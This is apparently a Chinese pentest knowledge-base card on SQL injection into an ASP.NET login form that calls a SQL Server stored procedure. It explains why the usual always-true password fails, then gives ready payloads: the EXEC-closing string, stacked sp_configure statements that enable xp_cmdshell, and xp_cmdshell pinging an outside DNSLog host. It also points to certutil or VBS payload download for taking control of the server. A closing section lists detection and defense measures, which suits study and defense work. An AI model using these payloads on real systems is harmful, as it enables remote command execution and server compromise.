---
id: web-generic-sqli-mssql-stored-proc-login-stacked-xpcmdshell
title: ASP.NET 登录框调 SQL Server 存储过程校验：AND/OR 万能密码在 EXEC 语法处报错，用 11','xx'-- 闭合参数后堆叠 xp_cmdshell 开命令执行
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-stored-proc-login-injection-stacked-xpcmdshell
tags:
- web
- sqli
- mssql
- sqlserver
- stored-procedure
- stacked-query
- xp-cmdshell
- aspnet
- login-bypass
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1317
  verified_at: '2026-12-16T01:32:52+08:00'
  notes: 已对照原文全文与46张图片核对：img07-16 显示登录分步提示、admin' 报 SqlException、x' or 'x'='x-- 报关键字 or 语法错误、11'-- 报 select_S_zhu 缺 @xxid、11','xx'-- 闭合 EXEC 后返回正常；sp_configure/xp_cmdshell 堆叠与 ping dnslog 验证（img15-17）与原文一致，参数名 Zhming/mma 与截图一致；原文未给组件版本，无 affected_versions、cve 为空正确；未执行 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-stored-proc-login-stacked-xpcmdshell/
draft: false
kb_aliases:
- SQL Server 存储过程注入
- 登录框 存储过程 万能密码失效
- EXEC 语法 关键字 or 附近有语法错误
- select_S_zhu 存储过程
- mssql 堆叠 xp_cmdshell
- ASP.NET 登录 SQL 注入 getshell
---

## 一句话结论

ASP.NET 登录接口用 SQL Server 存储过程分别校验账号与密码（EXEC 语句直接传两个字符串参数）时，单引号会报 `SqlException` 语法错，但常规 `' or 'x'='x--` 万能密码会在 EXEC 语法处报「关键字 'or' 附近有语法错误」而失败；改用 `11','xx'--` 补齐存储过程参数闭合 EXEC 后，SQL Server 默认允许堆叠查询，追加 `;exec master..xp_cmdshell ...` 即可开 xp_cmdshell 执行系统命令。

## 原理

- **分步校验泄露结构**：输入不存在的用户名提示「不存在该帐户」，存在用户名+错误密码提示「密码输入有问题」——账号与密码校验分离，且报错暴露底层为 `System.Data.SqlClient.SqlException`（SQL Server）。
- **单引号探针**：密码填 `'` 触发 `'123123' 附近有语法错误。字符串 '' 后的引号不完整`，确认密码被拼进 SQL 字符串字面量。
- **为什么万能密码失败**：SQL 错误「关键字 'or' 附近有语法错误」说明校验不是普通 `WHERE username='..' and password='..'`，而是调用存储过程，形如 `execute select_S_zhu 'user','pass'`（两个参数）。在 EXEC 的参数位置闭合引号后写 `or ...` 属于非法 T-SQL 语法，无法在其后构造布尔表达式。
- **探测存储过程签名**：密码 `11'--` 时 `--` 注释掉后面的参数/语段，报错「过程或函数 'select_S_zhu' 需要参数 '@xxid'，但未提供该参数」——证实调用的是带参存储过程 `select_S_zhu`，`--` 把 `@xxid` 参数吃掉了。单独 `11'` 则因字符串未闭合报 `'2010001' 附近有语法错误`。
- **闭合 EXEC**：`11','xx'--` 把密码参数补成两个合法字面量 `'11','xx'` 并注释余下部分，错误消失、页面返回正常业务提示——EXEC 语法闭合成功，注入点可用。
- **堆叠查询**：SQL Server 默认允许多语句堆叠，用 `;` 接任意 T-SQL：`';EXEC sp_configure ...;RECONFIGURE;...` 打开 `xp_cmdshell`，再 `;exec master..xp_cmdshell "命令"--` 执行系统命令（xp_cmdshell 默认不回显，需带外）。

## 触发条件

- 登录参数（用户名或密码）被拼进 SQL Server 语句或作为 EXEC 存储过程参数未参数化。
- 目标数据库账号具备执行堆叠语句的权限（SQL Server 默认 OpenRowSet/多语句允许；xp_cmdshell 需 sysadmin 或相应权限，开启 advanced options 后才能 enable）。
- 应用把 SQL 异常/错误信息回显到页面（本例完整 `SqlException` 文本），便于判断闭合方式。
- Web 请求参数可经 URL 编码承载 `'`、`;`、`%26` 等字符。

## 利用步骤

1. 探测账号/密码校验是否分离（错误提示不同），并用 `'` 触发 SqlException 确认 SQL Server 拼接。
2. 试 `' or 1=1--` 看到「关键字 'or' 附近有语法错误」→ 判断为存储过程 EXEC 参数上下文，改用闭合参数：`11'--` 看缺参报错（暴露过程名 `select_S_zhu` 与 `@xxid`），再试 `11','xx'--` 使错误消失。
3. 堆叠开启 xp_cmdshell：
   `11','xx';EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;--`
4. 执行命令验证（无回显用 ping/dnslog 或 whoami 重定向到文件）：
   `11','xx';exec master..xp_cmdshell "ping <sub>.ceye.io"--`
5. 后续用 xp_cmdshell 写 VBS 下载器 / certutil 下载载荷上线（另见关联）。

## PoC

```http
# 登录请求参数为 Zhming / mma（账号/密码），逐步探测：
POST /public/login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

Zhming=admin&mma=admin'            -> SqlException: '...' 附近有语法错误，字符串引号不完整
Zhming=admin&mma=x' or 'x'='x--    -> 关键字 'or' 附近有语法错误
Zhming=admin&mma=11'--             -> 过程或函数 'select_S_zhu' 需要参数 '@xxid'，但未提供该参数
Zhming=admin&mma=11','xx'--        -> 无 SQL 报错（EXEC 参数闭合成功）

# 堆叠开 xp_cmdshell
Zhming=admin&mma=11','xx';EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;--

# 执行命令（用 DNS 探测验证）
Zhming=admin&mma=11','xx';exec master..xp_cmdshell "ping <sub>.ceye.io"--
```

## 变体与关联

- 变体：若存储过程调用只有一个参数或参数位置不同，按 `'--` 的缺参报错逐步补齐 `','xx'--` 的闭合形态。
- 变体：有回显的 xp_cmdshell（如 sqlmap --os-shell）可直接执行命令；无回显时走 DNSLog 带外或证书/DNS（见关联卡）。
- 关联：[[pentest-c2-windows-cmd-only-webroot-path-dns-and-reference-file-exfil]]（certutil+findstr+nslookup 的 DNSLog / Web 目录参照物外带）、[[pentest-initial-access-mssql-xpcmdshell-noecho-mshta-hta-c2]]（xp_cmdshell 无回显改 mshta 上线）、[[pentest-initial-access-mssql-xpcmdshell-certutil-single-command-download]]（xp_cmdshell 128 字符限制下 certutil 单条下载）、[[web-generic-sqli-mssql-backup-sp-makewebtask-webshell]]（mssql 写文件 webshell 另一路径）。
- 边界：参数化查询/ORM 绑定、SQL 错误被屏蔽、堆叠查询被驱动/中间件拦截、账号非 sysadmin 或 xp_cmdshell 被策略禁用时失效。

## 检测与防御

- 检测：登录参数中出现 `'`、`--`、`;`、`xp_cmdshell`、`sp_configure`、`RECONFIGURE`；同一登录接口短时间内多种引号/注释组合试探；数据库日志中 xp_cmdshell/config 变更。
- 防御：全部使用参数化查询（SqlParameter）或 ORM，存储过程内部也不拼接参数；登录接口屏蔽具体 SQL 异常，返回统一错误；数据库账号最小权限（禁用 sysadmin）；关闭 xp_cmdshell 并限制 `sp_configure`；部署 WAF 拦截 mssql 堆叠与 xp_cmdshell 特征。
